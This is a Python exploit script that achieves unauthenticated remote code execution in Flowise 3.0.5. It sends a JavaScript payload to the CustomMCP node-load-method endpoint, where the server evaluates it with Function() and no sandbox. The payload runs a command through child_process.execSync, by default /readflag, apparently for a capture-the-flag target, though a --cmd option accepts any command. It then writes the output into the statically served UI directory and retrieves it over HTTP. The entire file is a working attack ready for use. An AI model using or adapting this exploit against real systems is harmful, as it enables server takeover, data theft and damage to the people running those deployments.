#!/usr/bin/env python3
"""flowise-old: unauthenticated RCE in Flowise 3.0.5 via the CustomMCP node-load-method sink.

POST /api/v1/node-load-method/customMCP -> controllers/nodes.getSingleNodeAsyncOptions
  -> services/nodes.getSingleNodeAsyncOptions -> CustomMCP.getTools(nodeData)
  -> convertToValidJSONString(nodeData.inputs.mcpServerConfig)
  -> Function('return ' + inputString)()          <-- main-realm eval, no sandbox (CVE-2025-59528 class)

Payload runs /readflag in the main realm and writes the output into the flowise-ui build
directory, which the app serves statically, so the flag comes back over plain HTTP.

usage: flowise-old-rce.py http://host:port [--cmd CMD]
"""
import json
import sys
import uuid
import urllib.request

SINK = "/api/v1/node-load-method/customMCP"
UI = "/usr/local/lib/node_modules/flowise/node_modules/flowise-ui/build"


def post(url, body, timeout=60):
    req = urllib.request.Request(
        url,
        data=json.dumps(body).encode(),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def get(url, timeout=30):
    try:
        with urllib.request.urlopen(url, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")


def main():
    base = sys.argv[1].rstrip("/")
    cmd = "/readflag"
    if "--cmd" in sys.argv:
        cmd = sys.argv[sys.argv.index("--cmd") + 1]
    # unique name so a stale file from an earlier run cannot pass as proof
    name = "zz_%s.txt" % uuid.uuid4().hex[:8]

    expr = (
        "(function(){"
        "var m=process.mainModule;"
        "var p=m.require('child_process');"
        "var f=m.require('fs');"
        "var o='';"
        "try{o=p.execSync(%s).toString()}catch(e){o='ERR:'+e.message}"
        "f.writeFileSync(%s,o);"
        "return {}"
        "})()" % (json.dumps(cmd), json.dumps(UI + "/" + name))
    )

    code, body = post(base + SINK, {"loadMethod": "listActions", "inputs": {"mcpServerConfig": expr}})
    print("[*] POST %s -> %s %s" % (SINK, code, body[:200].replace("\n", " ")))

    code, out = get("%s/%s" % (base, name))
    # the SPA catch-all answers 200 with index.html for unknown paths, so check the body
    if "<!DOCTYPE html>" in out:
        print("[!] GET /%s -> %s but the body is the SPA index.html, the file was not served" % (name, code))
        return 1
    print("[*] GET /%s -> %s" % (name, code))
    print("[*] output:")
    print(out.strip())
    return 0


if __name__ == "__main__":
    sys.exit(main())
